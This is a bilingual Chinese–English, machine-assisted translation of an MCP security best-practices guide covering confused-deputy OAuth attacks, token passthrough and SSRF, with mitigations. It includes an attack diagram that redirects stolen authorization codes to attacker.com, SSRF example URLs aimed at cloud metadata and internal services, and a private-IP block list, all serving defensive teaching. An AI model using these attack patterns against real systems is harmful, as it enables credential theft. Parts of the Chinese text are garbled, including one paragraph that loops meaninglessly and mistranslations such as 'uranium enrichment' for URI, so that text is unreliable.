---
title: "安全最佳实践"
outline: 2
prev: false
next: false
editLink: false
---

# 安全最佳实践

[译文目录](/mcp/official)　/　2026-07-28 · 正式版　/　[英文源文件](https://github.com/modelcontextprotocol/modelcontextprotocol/blob/aa5ff743903c20d5e6af50f16eeb0418705ea063/docs/docs/2026-07-28/tutorials/security/security_best_practices.mdx)

> Security Best Practices
>
> MCP 项目贡献者原作 · LearnAgent 非官方机辅译文 · [许可与校订说明](/mcp/official#license)

MCP 实施工作的安全考虑、攻击载体和最佳做法

<details class="mcp-en"><summary>英文对照</summary><p>Security considerations, attack vectors, and best practices for MCP implementations</p></details>

## 简介

### 宗旨和范围

该文件为 模型上下文协议 ( MCP )提供了安全考虑，补充了 MCP 授权规范。 该文件确定了安全风险、攻击载体以及具体针对 MCP 实施的最佳做法。

[授权](/mcp/zh/specification/2026-07-28/basic/authorization/overview)

<details class="mcp-en"><summary>英文对照</summary><p>This document provides security considerations for the Model Context Protocol (MCP), complementing the MCP Authorization specification. This document identifies security risks, attack vectors, and best practices specific to MCP implementations.</p></details>

本文的主要受众包括实施 MCP 授权流的开发者， MCP 服务器操作员，以及评价 MCP -基于系统的安全专业人员。 该文件应与 MCP 授权规范和 OAuth 2.0 安全最佳做法一并阅读。

[参考链接](https://datatracker.ietf.org/doc/html/rfc9700)

<details class="mcp-en"><summary>英文对照</summary><p>The primary audience for this document includes developers implementing MCP authorization flows, MCP server operators, and security professionals evaluating MCP-based systems. This document should be read alongside the MCP Authorization specification and OAuth 2.0 security best practices.</p></details>

## 攻击和减轻影响

本节详细描述了对 MCP 实施的攻击，以及可能的反措施。

<details class="mcp-en"><summary>英文对照</summary><p>This section gives a detailed description of attacks on MCP implementations, along with potential countermeasures.</p></details>

### 被混淆的副问题

攻击者可以利用 MCP 连接第三方API的代理服务器，产生"被混淆的副手"的弱点。 这种攻击使得恶意客户通过利用静态客户ID，动态客户注册，以及同意饼干的组合，在未经用户适当同意的情况下获得授权码。

[confused deputy](https://en.wikipedia.org/wiki/Confused_deputy_problem)

<details class="mcp-en"><summary>英文对照</summary><p>Attackers can exploit MCP proxy servers that connect to third-party APIs, creating "confused deputy" vulnerabilities. This attack allows malicious clients to obtain authorization codes without proper user consent by exploiting the combination of static client IDs, dynamic client registration, and consent cookies.</p></details>

**说明**

从协议版本 `2026-07-28` 起，动态客户端注册已弃用。 攻击仍然适用于 MCP 支持它的代理服务器。

[已弃用与已移除的功能](/mcp/zh/specification/2026-07-28/deprecated)

<details class="mcp-en"><summary>英文对照</summary><p>Dynamic Client Registration is deprecated as of protocol version &#96;2026-07-28&#96;. The attack still applies to MCP proxy servers that support it.</p></details>

#### 术语

MCP 代理服务器：一个 MCP 服务器，连接 MCP 客户端到第三方API，在将操作委托给第三方API同时提供 MCP 特性，并作为单一 OAuth 客户端到第三方API服务器。

<details class="mcp-en"><summary>英文对照</summary><p>MCP Proxy Server : An MCP server that connects MCP clients to third-party APIs, offering MCP features while delegating operations and acting as a single OAuth client to the third-party API server.</p></details>

第三方授权服务器：保护第三方API的授权服务器。 它可能缺乏动态客户端注册支持，要求 MCP 代理对所有请求使用静态客户端ID.

<details class="mcp-en"><summary>英文对照</summary><p>Third-Party Authorization Server : Authorization server that protects the third-party API. It may lack dynamic client registration support, requiring the MCP proxy to use a static client ID for all requests.</p></details>

第三方 API: 提供实际 API 功能的保护资源服务器。 访问此API需要第三方授权服务器发布的令牌。

<details class="mcp-en"><summary>英文对照</summary><p>Third-Party API : The protected resource server that provides the actual API functionality. Access to this API requires tokens issued by the third-party authorization server.</p></details>

静态客户端ID:一个固定的 OAuth 2.0 客户端标识符，由 MCP 代理服务器在与第三方授权服务器通信时使用。 此客户端ID指 MCP 服务器作为客户端代理第三方API. 对所有 MCP 服务器到第三方API交互的值是相同的，无论哪一个 MCP 客户端发起请求。

<details class="mcp-en"><summary>英文对照</summary><p>Static Client ID : A fixed OAuth 2.0 client identifier used by the MCP proxy server when communicating with the third-party authorization server. This Client ID refers to the MCP server acting as a client to the Third-Party API. It is the same value for all MCP server to Third-Party API interactions regardless of which MCP client initiated the request.</p></details>

#### 脆弱条件

如果具备下列所有条件，这种攻击就成为可能：

<details class="mcp-en"><summary>英文对照</summary><p>This attack becomes possible when all of the following conditions are present:</p></details>

- MCP 代理服务器使用带有第三方授权服务器的静态客户端ID

<details class="mcp-en"><summary>英文对照</summary><p>- MCP proxy server uses a static client ID with a third-party authorization server</p></details>

- MCP 代理服务器允许 MCP 客户端动态注册(每个客户端都获得自己的客户端\_id)

<details class="mcp-en"><summary>英文对照</summary><p>- MCP proxy server allows MCP clients to dynamically register (each getting their own client_id)</p></details>

- 第三方授权服务器在第一次授权后设置了同意饼干

<details class="mcp-en"><summary>英文对照</summary><p>- The third-party authorization server sets a consent cookie after the first authorization</p></details>

- MCP 代理服务器在向第三方授权前不执行适当的每个客户同意

<details class="mcp-en"><summary>英文对照</summary><p>- MCP proxy server does not implement proper per-client consent before forwarding to third-party authorization</p></details>

#### 建筑和攻击流

##### 正常 OAuth 代理用法( 征得用户同意)

*mermaid*

<pre v-pre><code>sequenceDiagram&#10;    participant UA as User-Agent (Browser)&#10;    participant MC as MCP Client&#10;    participant M as MCP Proxy Server&#10;    participant TAS as Third-Party Authorization Server&#10;&#10;    Note over UA,M: Initial Auth flow completed&#10;&#10;    Note over UA,TAS: Step 1: Legitimate user consent for Third Party Server&#10;&#10;    M-&gt;&gt;UA: Redirect to third party authorization server&#10;    UA-&gt;&gt;TAS: Authorization request (client_id: mcp-proxy)&#10;    TAS-&gt;&gt;UA: Authorization consent screen&#10;    Note over UA: Review consent screen&#10;    UA-&gt;&gt;TAS: Approve&#10;    TAS-&gt;&gt;UA: Set consent cookie for client ID: mcp-proxy&#10;    TAS-&gt;&gt;UA: 3P Authorization code + redirect to mcp-proxy-server.com&#10;    UA-&gt;&gt;M: 3P Authorization code&#10;    Note over M,TAS: Exchange 3P code for 3P token&#10;    Note over M: Generate MCP authorization code&#10;    M-&gt;&gt;UA: Redirect to MCP Client with MCP authorization code&#10;&#10;    Note over M,UA: Exchange code for token, etc.</code></pre>

##### 恶意 OAuth 代理用法(skips用户同意)

*mermaid*

<pre v-pre><code>sequenceDiagram&#10;    participant UA as User-Agent (Browser)&#10;    participant M as MCP Proxy Server&#10;    participant TAS as Third-Party Authorization Server&#10;    participant A as Attacker&#10;&#10;&#10;    Note over UA,A: Step 2: Attack (leveraging existing cookie, skipping consent)&#10;    A-&gt;&gt;M: Dynamically register malicious client, redirect_uri: attacker.com&#10;    A-&gt;&gt;UA: Sends malicious link&#10;    UA-&gt;&gt;TAS: Authorization request (client_id: mcp-proxy) + consent cookie&#10;    rect rgba(255, 17, 0, 0.67)&#10;    TAS-&gt;&gt;TAS: Cookie present, consent skipped&#10;    end&#10;&#10;   TAS-&gt;&gt;UA: 3P Authorization code + redirect to mcp-proxy-server.com&#10;   UA-&gt;&gt;M: 3P Authorization code&#10;   Note over M,TAS: Exchange 3P code for 3P token&#10;   Note over M: Generate MCP authorization code&#10;   M-&gt;&gt;UA: Redirect to attacker.com with MCP Authorization code&#10;   UA-&gt;&gt;A: MCP Authorization code delivered to attacker.com&#10;   Note over M,A: Attacker exchanges MCP code for MCP token&#10;   A-&gt;&gt;M: Attacker impersonates user to MCP server</code></pre>

#### 风险描述

当一个 MCP 代理服务器使用静态客户端ID以第三方授权服务器进行认证时，以下攻击成为可能：使用一个静态客户端ID进行认证时，使用一个第三方授权服务器进行认证时，使用一个静态客户端ID进行认证时，使用一个静态客户端的服务器进行认证时，使用一个静态客户端ID进行认证时，使用一个第三方授权服务器进行认证时，使用以下攻击就有可能发生：使用一个静态客户端的服务器进行身份验证时，使用一个静态客户端的用户端进行身份验证时，使用一个静态客户端身份验证时，使用一个静态客户端身份验证时，使用一个静态客户端的服务器进行身份验证时，使用一个

<details class="mcp-en"><summary>英文对照</summary><p>When an MCP proxy server uses a static client ID to authenticate with a third-party authorization server, the following attack becomes possible:</p></details>

1. 一个用户通常通过 MCP 代理服务器进行认证，以访问第三方API

<details class="mcp-en"><summary>英文对照</summary><p>1. A user authenticates normally through the MCP proxy server to access the third-party API</p></details>

2. 在此流量中，第三方授权服务器在用户代理上设置了饼干，表示对静态客户端ID的同意

<details class="mcp-en"><summary>英文对照</summary><p>2. During this flow, the third-party authorization server sets a cookie on the user agent indicating consent for the static client ID</p></details>

3. 攻击者后来向用户发送包含一个精心设计的授权请求的恶意链接，其中包含一个恶意重定向的 URI 以及一个新的动态注册客户端ID

<details class="mcp-en"><summary>英文对照</summary><p>3. An attacker later sends the user a malicious link containing a crafted authorization request which contains a malicious redirect URI along with a new dynamically registered client ID</p></details>

4. 当用户点击链接时，他们的浏览器仍然持有来自先前合法请求的同意 cookie

<details class="mcp-en"><summary>英文对照</summary><p>4. When the user clicks the link, their browser still has the consent cookie from the previous legitimate request</p></details>

5. 第三方授权服务器检测到饼干并跳过同意屏幕

<details class="mcp-en"><summary>英文对照</summary><p>5. The third-party authorization server detects the cookie and skips the consent screen</p></details>

6. MCP 授权码被重定向到攻击者的服务器(在动态客户端注册时在恶意 `redirect_uri` 参数中指定)

[客户端注册](/mcp/zh/specification/2026-07-28/basic/authorization/client-registration)

<details class="mcp-en"><summary>英文对照</summary><p>6. The MCP authorization code is redirected to the attacker's server (specified in the malicious &#96;redirect_uri&#96; parameter during dynamic client registration)</p></details>

7. 攻击者在未经用户明确批准的情况下，将窃取的授权码交换为 MCP 服务器的访问符

<details class="mcp-en"><summary>英文对照</summary><p>7. The attacker exchanges the stolen authorization code for access tokens for the MCP server without the user's explicit approval</p></details>

8. 攻击者现在可以进入第三方API作为失密的用户

<details class="mcp-en"><summary>英文对照</summary><p>8. The attacker now has access to the third-party API as the compromised user</p></details>

#### 缓解措施

为防止混淆副攻击， MCP 代理服务器 必须 实施每个客户的同意和适当的安全控制，详情如下。

<details class="mcp-en"><summary>英文对照</summary><p>To prevent confused deputy attacks, MCP proxy servers MUST implement per-client consent and proper security controls as detailed below.</p></details>

##### 实施 " 同意流程 "

以下图显示如何在第三方授权流之前正确执行每个客户的同意：

<details class="mcp-en"><summary>英文对照</summary><p>The following diagram shows how to properly implement per-client consent that runs before the third-party authorization flow:</p></details>

*mermaid*

<pre v-pre><code>sequenceDiagram&#10;    participant Client as MCP Client&#10;    participant Browser as User's Browser&#10;    participant MCP as MCP Server&#10;    participant ThirdParty as Third-Party AuthZ Server&#10;&#10;    Note over Client,ThirdParty: 1. Client Registration (Dynamic)&#10;    Client-&gt;&gt;MCP: Register with redirect_uri&#10;    MCP--&gt;&gt;Client: client_id&#10;&#10;    Note over Client,ThirdParty: 2. Authorization Request&#10;    Client-&gt;&gt;Browser: Open MCP server authorization URL&#10;    Browser-&gt;&gt;MCP: GET /authorize?client_id=...&amp;redirect_uri=...&#10;&#10;    alt Check MCP Server Consent&#10;        MCP-&gt;&gt;MCP: Check consent for this client_id&#10;        Note over MCP: Not previously approved&#10;    end&#10;&#10;    MCP-&gt;&gt;Browser: Show MCP server-owned consent page&#10;    Note over Browser: "Allow [Client Name] to access [Third-Party API]?"&#10;    Browser-&gt;&gt;MCP: POST /consent (approve)&#10;    MCP-&gt;&gt;MCP: Store consent decision for client_id&#10;&#10;    Note over Client,ThirdParty: 3. Forward to Third-Party&#10;    MCP-&gt;&gt;Browser: Redirect to third-party /authorize&#10;    Note over MCP: Use static client_id for third-party&#10;&#10;    Browser-&gt;&gt;ThirdParty: Authorization request (static client_id)&#10;    ThirdParty-&gt;&gt;Browser: User authenticates &amp; consents&#10;    ThirdParty-&gt;&gt;Browser: Redirect with auth code&#10;&#10;    Browser-&gt;&gt;MCP: Callback with third-party code&#10;    MCP-&gt;&gt;ThirdParty: Exchange code for token (using static client_id)&#10;    MCP-&gt;&gt;Browser: Redirect to client's registered redirect_uri</code></pre>

##### 所需保护

互认的同意存储

<details class="mcp-en"><summary>英文对照</summary><p>Per-Client Consent Storage</p></details>

MCP 代理服务器 必须 :

<details class="mcp-en"><summary>英文对照</summary><p>MCP proxy servers MUST:</p></details>

- 维持一个经核准的 `client_id` 每个用户的数值登记册

<details class="mcp-en"><summary>英文对照</summary><p>- Maintain a registry of approved &#96;client_id&#96; values per user</p></details>

-在启动第三方授权流之前检查该登记处

<details class="mcp-en"><summary>英文对照</summary><p>- Check this registry before initiating the third-party authorization flow</p></details>

- 安全存储同意决定(服务器侧数据库，或服务器特定饼干)

<details class="mcp-en"><summary>英文对照</summary><p>- Store consent decisions securely (server-side database, or server specific cookies)</p></details>

同意要求

<details class="mcp-en"><summary>英文对照</summary><p>Consent UI Requirements</p></details>

MCP - 级别同意页 必须 :

<details class="mcp-en"><summary>英文对照</summary><p>The MCP-level consent page MUST:</p></details>

- 明确识别请求人 MCP 客户姓名

<details class="mcp-en"><summary>英文对照</summary><p>- Clearly identify the requesting MCP client by name</p></details>

- 显示所请求的第三方 API 范围

<details class="mcp-en"><summary>英文对照</summary><p>- Display the specific third-party API scopes being requested</p></details>

- 显示注册 `redirect_uri` 将发送的符号

<details class="mcp-en"><summary>英文对照</summary><p>- Show the registered &#96;redirect_uri&#96; where tokens will be sent</p></details>

- 实施CSRF保护(例如，状态参数、CSRF标志)

<details class="mcp-en"><summary>英文对照</summary><p>- Implement CSRF protection (e.g., state parameter, CSRF tokens)</p></details>

-通过 `frame-ancestors` CSP指令或 `X-Frame-Options: DENY` 防止侵入，防止点击

<details class="mcp-en"><summary>英文对照</summary><p>- Prevent iframing via &#96;frame-ancestors&#96; CSP directive or &#96;X-Frame-Options: DENY&#96; to prevent clickjacking</p></details>

同意 Cookie 安全

<details class="mcp-en"><summary>英文对照</summary><p>Consent Cookie Security</p></details>

如果使用饼干追踪同意决定，则 必须 :

<details class="mcp-en"><summary>英文对照</summary><p>If using cookies to track consent decisions, they MUST:</p></details>

- 饼干名称使用 `Host-` 前缀

<details class="mcp-en"><summary>英文对照</summary><p>- Use &#96;Host-&#96; prefix for cookie names</p></details>

- 设置 `Secure` , `HttpOnly` ，和 `SameSite=Lax` 属性

<details class="mcp-en"><summary>英文对照</summary><p>- Set &#96;Secure&#96;, &#96;HttpOnly&#96;, and &#96;SameSite=Lax&#96; attributes</p></details>

- 加密签名或使用服务器侧会话

<details class="mcp-en"><summary>英文对照</summary><p>- Be cryptographically signed or use server-side sessions</p></details>

- 绑定具体 `client_id` (不仅仅是"用户同意")

<details class="mcp-en"><summary>英文对照</summary><p>- Bind to the specific &#96;client_id&#96; (not just "user has consented")</p></details>

重定向 URI 验证

<details class="mcp-en"><summary>英文对照</summary><p>Redirect URI Validation</p></details>

MCP 代理服务器 必须 :

<details class="mcp-en"><summary>英文对照</summary><p>The MCP proxy server MUST:</p></details>

- 验证 `redirect_uri` 在授权请求中与注册的铀浓缩物完全一致

<details class="mcp-en"><summary>英文对照</summary><p>- Validate that the &#96;redirect_uri&#96; in authorization requests exactly matches the registered URI</p></details>

-如果 `redirect_uri` 已更改，而未重新登记，则驳回请求

<details class="mcp-en"><summary>英文对照</summary><p>- Reject requests if the &#96;redirect_uri&#96; has changed without re-registration</p></details>

- 使用精确的字符串匹配(不是图案匹配或通配符)

<details class="mcp-en"><summary>英文对照</summary><p>- Use exact string matching (not pattern matching or wildcards)</p></details>

OAuth 状态参数验证

<details class="mcp-en"><summary>英文对照</summary><p>OAuth State Parameter Validation</p></details>

OAuth `state` 参数对于防止授权码截取和CSRF攻击至关重要。 适当的状态验证确保了在授权终点的许可批准在召回终点得到执行。

<details class="mcp-en"><summary>英文对照</summary><p>The OAuth &#96;state&#96; parameter is critical to prevent authorization code interception and CSRF attacks. Proper state validation ensures that consent approval at the authorization endpoint is enforced at the callback endpoint.</p></details>

MCP 执行 OAuth 流量 必须 的代理服务器：

<details class="mcp-en"><summary>英文对照</summary><p>MCP proxy servers implementing OAuth flows MUST:</p></details>

-为每项授权请求生成加密安全随机值 `state`

<details class="mcp-en"><summary>英文对照</summary><p>- Generate a cryptographically secure random &#96;state&#96; value for each authorization request</p></details>

- 只有在明确同意后，才将 `state` 值服务器侧(在安全的会话商店或加密饼干中)存储

<details class="mcp-en"><summary>英文对照</summary><p>- Store the &#96;state&#96; value server-side (in a secure session store or encrypted cookie) only after consent has been explicitly approved</p></details>

-在重新定向到第三方身份提供者之前(在同意批准之前)设定 `state` 跟踪饼干/会议

<details class="mcp-en"><summary>英文对照</summary><p>- Set the &#96;state&#96; tracking cookie/session immediately before redirecting to the third-party identity provider (not before consent approval)</p></details>

-在回调端点验证 `state` 查询参数与回调请求的饼干或以饼干为基础的请求会话中存储的数值完全一致

<details class="mcp-en"><summary>英文对照</summary><p>- Validate at the callback endpoint that the &#96;state&#96; query parameter exactly matches the stored value in the callback request's cookies or in the request's cookie-based session</p></details>

- 拒绝任何在 `state` 参数缺失或不符的情况下的回调请求

<details class="mcp-en"><summary>英文对照</summary><p>- Reject any callback requests where the &#96;state&#96; parameter is missing or does not match</p></details>

-确保 `state` 值是单用途(在验证后删除)，且过期时间短(如10分钟)

<details class="mcp-en"><summary>英文对照</summary><p>- Ensure &#96;state&#96; values are single-use (delete after validation) and have a short expiration time (e.g., 10 minutes)</p></details>

包含 `state` 值 不得 的同意饼干或会话被设定到用户在 MCP 服务器的授权端点批准同意屏幕后。 在同意批准之前设定这个饼干使得同意屏幕无效，因为攻击者可以通过精心策划恶意授权请求来绕过它。

<details class="mcp-en"><summary>英文对照</summary><p>The consent cookie or session containing the &#96;state&#96; value MUST NOT be set until after the user has approved the consent screen at the MCP server's authorization endpoint. Setting this cookie before consent approval renders the consent screen ineffective, as an attacker could bypass it by crafting a malicious authorization request.</p></details>

### 托肯传球

"托肯传球"是反派式的，一个 MCP 服务器接受一个 MCP 客户端的信号，而没有验证这些信号是否被适当发售\_到 MCP 服务器\_，然后通过它们传递到下游API.

<details class="mcp-en"><summary>英文对照</summary><p>"Token passthrough" is an anti-pattern where an MCP server accepts tokens from an MCP client without validating that the tokens were properly issued _to the MCP server_ and passes them through to the downstream API.</p></details>

攻击者可以获得未经授权的访问权或以其他方式损害一个 MCP 服务器，如果服务器接受为其他资源发布的令牌。 这种脆弱性有两个关键方面：

<details class="mcp-en"><summary>英文对照</summary><p>An attacker can gain unauthorized access or otherwise compromise an MCP server if the server accepts tokens issued for other resources. This vulnerability has two critical dimensions:</p></details>

1. 观众验证失败。 当一个 MCP 服务器没有验证是否专门为其准备了代币(例如，通过观众主张，如RFC9068所述)，它可能接受最初为其他服务发行的代币。 这打破了一个基本的 OAuth 安全边界，允许攻击者在不同的服务上重复使用合法的信物，而这种信物是超出预期的。

[RFC9068](https://www.rfc-editor.org/rfc/rfc9068.html)

<details class="mcp-en"><summary>英文对照</summary><p>1. Audience validation failures. When an MCP server doesn't verify that tokens were specifically intended for it (for example, via the audience claim, as mentioned in RFC9068), it may accept tokens originally issued for other services. This breaks a fundamental OAuth security boundary, allowing attackers to reuse legitimate tokens across different services than intended.</p></details>

2. 托肯传球 如果 MCP 服务器不仅接受有不正确受众的符号，而且还将这些未修改的符号转发给下游服务，那么就有可能引起"被混淆的副手"问题， ，下游API可能错误地相信该符号，仿佛它来自 MCP 服务器，或者假设该符号被上游API验证。

["confused deputy" problem](https://modelcontextprotocol.io/docs/2026-07-28/tutorials/security/security_best_practices#confused-deputy-problem)

<details class="mcp-en"><summary>英文对照</summary><p>2. Token passthrough. If the MCP server not only accepts tokens with incorrect audiences but also forwards these unmodified tokens to downstream services, it can potentially cause the "confused deputy" problem, where the downstream API may incorrectly trust the token as if it came from the MCP server or assume the token was validated by the upstream API.</p></details>

#### 风险

授权规范明确禁止通过调用，因为它引入了若干安全风险，其中包括：

[授权](/mcp/zh/specification/2026-07-28/basic/authorization/overview)

<details class="mcp-en"><summary>英文对照</summary><p>Token passthrough is explicitly forbidden in the authorization specification as it introduces a number of security risks, that include:</p></details>

- 安全控制循环

<details class="mcp-en"><summary>英文对照</summary><p>- Security Control Circumvention</p></details>

- MCP 服务器或下游API可能实施重要的安全控制，如取决于象征性受众或其他证书限制的费率限制，请求验证，或流量监测。 如果客户端可以直接与下游API取得和使用符符，而无需 MCP 服务器对其进行适当的验证或确保符符符是为正确的服务发布的，它们就绕过这些控制。

<details class="mcp-en"><summary>英文对照</summary><p>- The MCP Server or downstream APIs might implement important security controls like rate limiting, request validation, or traffic monitoring, that depend on the token audience or other credential constraints. If clients can obtain and use tokens directly with the downstream APIs without the MCP server validating them properly or ensuring that the tokens are issued for the right service, they bypass these controls.</p></details>

- 问责制和审计障碍问题

<details class="mcp-en"><summary>英文对照</summary><p>- Accountability and Audit Trail Issues</p></details>

- MCP 服务器将无法识别或区分 MCP 客户端在使用上游发行的访问符打调用时，可能会对 MCP 服务器不透明。

<details class="mcp-en"><summary>英文对照</summary><p>- The MCP Server will be unable to identify or distinguish between MCP Clients when clients are calling with an upstream-issued access token which may be opaque to the MCP Server.</p></details>

- 下游资源服务器的日志可能显示似乎来自不同身份来源的请求，而不是实际上在转发符号的 MCP 服务器。

<details class="mcp-en"><summary>英文对照</summary><p>- The downstream Resource Server's logs may show requests that appear to come from a different source with a different identity, rather than the MCP server that is actually forwarding the tokens.</p></details>

-这两个因素都使事件调查、控制和审计更加困难。

<details class="mcp-en"><summary>英文对照</summary><p>- Both factors make incident investigation, controls, and auditing more difficult.</p></details>

-如果 MCP 服务器通过符号，而未验证其请求(如角色，特权，或受众)或其他元数据，持有被盗符号的恶意角色可以使用该服务器作为数据过滤的代理。

<details class="mcp-en"><summary>英文对照</summary><p>- If the MCP Server passes tokens without validating their claims (e.g., roles, privileges, or audience) or other metadata, a malicious actor in possession of a stolen token can use the server as a proxy for data exfiltration.</p></details>

- 信任边界问题

<details class="mcp-en"><summary>英文对照</summary><p>- Trust Boundary Issues</p></details>

- 下游资源服务器向具体实体提供信托。 这种信任可能包括原产地或客户行为模式的假设。 打破这一信任边界可能导致出乎意料的问题。

<details class="mcp-en"><summary>英文对照</summary><p>- The downstream Resource Server grants trust to specific entities. This trust might include assumptions about origin or client behavior patterns. Breaking this trust boundary could lead to unexpected issues.</p></details>

-如果该信使被多个服务接受，而未进行适当的验证，一个损害一个服务的攻击者可以使用该信使来访问其他连接的服务。

<details class="mcp-en"><summary>英文对照</summary><p>- If the token is accepted by multiple services without proper validation, an attacker compromising one service can use the token to access other connected services.</p></details>

- 未来兼容性风险

<details class="mcp-en"><summary>英文对照</summary><p>- Future Compatibility Risk</p></details>

-即使一个 MCP 服务器今天开始作为"纯粹的代理"，它可能需要在稍后添加安全控制。 从适当的象征性观众分离开始，安全模式更容易演变。

<details class="mcp-en"><summary>英文对照</summary><p>- Even if an MCP Server starts as a "pure proxy" today, it might need to add security controls later. Starting with proper token audience separation makes it easier to evolve the security model.</p></details>

#### 缓解措施

MCP 服务器 不得 接受任何未明确为 MCP 服务器发布的符号。

<details class="mcp-en"><summary>英文对照</summary><p>MCP servers MUST NOT accept any tokens that were not explicitly issued for the MCP server.</p></details>

### 服务器- 系统请求伪造( SSRF)

服务器-Side请求伪造(SSRF)是一种攻击，攻击者可以诱导一个 MCP 客户端向意外目的地提出HTTP请求，可能访问内部网络资源，云元数据端点，或其他受保护的服务。

<details class="mcp-en"><summary>英文对照</summary><p>Server-Side Request Forgery (SSRF) is an attack where an attacker can induce an MCP client to make HTTP requests to unintended destinations, potentially accessing internal network resources, cloud metadata endpoints, or other protected services.</p></details>

#### 风险描述

在 OAuth 元数据发现期间， MCP 客户端从几个来源获取可以被恶意 MCP 服务器控制的URL:

<details class="mcp-en"><summary>英文对照</summary><p>During OAuth metadata discovery, MCP clients fetch URLs from several sources that could be controlled by a malicious MCP server:</p></details>

1. `resource_metadata` 从 `WWW-Authenticate` 标题中的 URL

<details class="mcp-en"><summary>英文对照</summary><p>1. The &#96;resource_metadata&#96; URL from the &#96;WWW-Authenticate&#96; header</p></details>

2. `authorization_servers` 来自保护资源元数据文档的 URL

<details class="mcp-en"><summary>英文对照</summary><p>2. The &#96;authorization_servers&#96; URLs from the Protected Resource Metadata document</p></details>

3. `token_endpoint` , `authorization_endpoint` ，以及授权服务器元数据的其他URL

<details class="mcp-en"><summary>英文对照</summary><p>3. The &#96;token_endpoint&#96;, &#96;authorization_endpoint&#96;, and other URLs from Authorization Server Metadata</p></details>

恶意 MCP 服务器可以使用URL指向内部资源的功能来填充这些字段，从而能够实现以下攻击模式：i / /

<details class="mcp-en"><summary>英文对照</summary><p>A malicious MCP server can populate these fields with URLs pointing to internal resources, enabling the following attack patterns:</p></details>

- 直接内部IP访问：URL像 `http://192.168.1.1/admin` 或 `http://10.0.0.1/api` 目标内部网络服务

<details class="mcp-en"><summary>英文对照</summary><p>- Direct internal IP access: URLs like &#96;http://192.168.1.1/admin&#96; or &#96;http://10.0.0.1/api&#96; target internal network services</p></details>

- 云元数据端点：URL 瞄准 `http://169.254.169.254/` (AWS/GCP/Azure元数据服务) 能够过滤云资和实例信息

<details class="mcp-en"><summary>英文对照</summary><p>- Cloud metadata endpoints: URLs targeting &#96;http://169.254.169.254/&#96; (AWS/GCP/Azure metadata service) can exfiltrate cloud credentials and instance information</p></details>

- localhost服务：像 `http://localhost:6379/` 这样的URL可以与local服务(Redis，数据库，管理员面板)交互。

<details class="mcp-en"><summary>英文对照</summary><p>- Localhost services: URLs like &#96;http://localhost:6379/&#96; can interact with local services (Redis, databases, admin panels)</p></details>

- DNS 重新绑定：在验证和使用之间改变DNS分辨率的域(例如 `https://attacker.com` 最初溶解为安全的IP，然后溶解为 `192.168.1.1` )

<details class="mcp-en"><summary>英文对照</summary><p>- DNS rebinding: Domains that change DNS resolution between validation and use (e.g., &#96;https://attacker.com&#96; resolving to a safe IP initially, then to &#96;192.168.1.1&#96;)</p></details>

- 重定向链：向内部资源重定向的普通外观URL

<details class="mcp-en"><summary>英文对照</summary><p>- Redirect chains: Normal-looking URLs that redirect to internal resources</p></details>

*mermaid*

<pre v-pre><code>sequenceDiagram&#10;    participant Client as MCP Client&#10;    participant MCP as Malicious MCP Server&#10;    participant Internal as Internal Service&#10;&#10;    Client-&gt;&gt;MCP: Connect to MCP server&#10;    MCP--&gt;&gt;Client: 401 + resource_metadata="http://169.254.169.254/..."&#10;&#10;    Note over Client: Client follows URL without validation&#10;    Client-&gt;&gt;Internal: GET http://169.254.169.254/latest/meta-data/&#10;    Internal--&gt;&gt;Client: Cloud credentials/metadata&#10;&#10;    Note over Client: Error or response details leak to attacker&#10;    Client-&gt;&gt;MCP: Subsequent request with error details</code></pre>

#### 风险

- 信誉释放：云元数据端点经常暴露IAM证书，API密钥和其他秘密。

<details class="mcp-en"><summary>英文对照</summary><p>- Credential exfiltration: Cloud metadata endpoints often expose IAM credentials, API keys, and other secrets</p></details>

- 内部网络侦察：错误信息显示内部网络地形和服务的信息

<details class="mcp-en"><summary>英文对照</summary><p>- Internal network reconnaissance: Error messages reveal information about internal network topology and services</p></details>

- 服务互动：POST请求(例如，对符号终点)可以触发内部服务突变

<details class="mcp-en"><summary>英文对照</summary><p>- Service interaction: POST requests (e.g., to token endpoints) can trigger mutations on internal services</p></details>

-防火墙绕行： MCP 客户端充当代理，绕过网络周边控制

<details class="mcp-en"><summary>英文对照</summary><p>- Firewall bypass: The MCP client acts as a proxy, bypassing network perimeter controls</p></details>

- 数据过滤：内部服务响应可能通过错误信息或 OAuth 流回反应给攻击者。

<details class="mcp-en"><summary>英文对照</summary><p>- Data exfiltration: Internal service responses may be reflected back to attackers through error messages or OAuth flows</p></details>

#### 缓解措施

MCP 部署在服务器上的客户 必须 考虑SSF风险，并在获取 OAuth - 相关URL时实施适当的缓解。 哪些保护是适当的，取决于您的网络环境。

<details class="mcp-en"><summary>英文对照</summary><p>MCP clients deployed to a server MUST consider SSRF risks and implement appropriate mitigations when fetching OAuth-related URLs. Which protections are appropriate depend on your network environment.</p></details>

强制执行 HTTPS

<details class="mcp-en"><summary>英文对照</summary><p>Enforce HTTPS</p></details>

MCP 客户 应该 生产环境中所有 OAuth - 相关的URL都需要HTTPS:

<details class="mcp-en"><summary>英文对照</summary><p>MCP clients SHOULD require HTTPS for all OAuth-related URLs in production environments:</p></details>

- 拒绝 `http://` URL，但开发期间的回路地址( `localhost` , `127.0.0.1` , `::1` )除外。

<details class="mcp-en"><summary>英文对照</summary><p>- Reject &#96;http://&#96; URLs except for loopback addresses (&#96;localhost&#96;, &#96;127.0.0.1&#96;, &#96;::1&#96;) during development</p></details>

-这与 OAuth 2.1 1.5 节一致，该节要求 HTTPS 适用于所有 OAuth 协议 URL，循环回转的 URI除外

[OAuth 2.1 Section 1.5](https://datatracker.ietf.org/doc/html/draft-ietf-oauth-v2-1-13#section-1.5)

<details class="mcp-en"><summary>英文对照</summary><p>- This aligns with OAuth 2.1 Section 1.5 which requires HTTPS for all OAuth protocol URLs except loopback redirect URIs</p></details>

-为发展/试验设想提供明确的选择退出机制

<details class="mcp-en"><summary>英文对照</summary><p>- Provide an explicit opt-out mechanism for development/testing scenarios</p></details>

块块私密IP范围

<details class="mcp-en"><summary>英文对照</summary><p>Block Private IP Ranges</p></details>

MCP 客户 应该 块请求私人和保留的IP地址范围，按照 RFC 9728 节7.7的建议：

[RFC 9728 Section 7.7](https://datatracker.ietf.org/doc/html/rfc9728#section-7.7)

<details class="mcp-en"><summary>英文对照</summary><p>MCP clients SHOULD block requests to private and reserved IP address ranges as recommended by RFC 9728 Section 7.7:</p></details>

- 私人IPv4范围： `10.0.0.0/8` , `172.16.0.0/12` , `192.168.0.0/16`

<details class="mcp-en"><summary>英文对照</summary><p>- Private IPv4 ranges: &#96;10.0.0.0/8&#96;, &#96;172.16.0.0/12&#96;, &#96;192.168.0.0/16&#96;</p></details>

- 循环： `127.0.0.0/8` , `::1` (明确允许发展时除外)

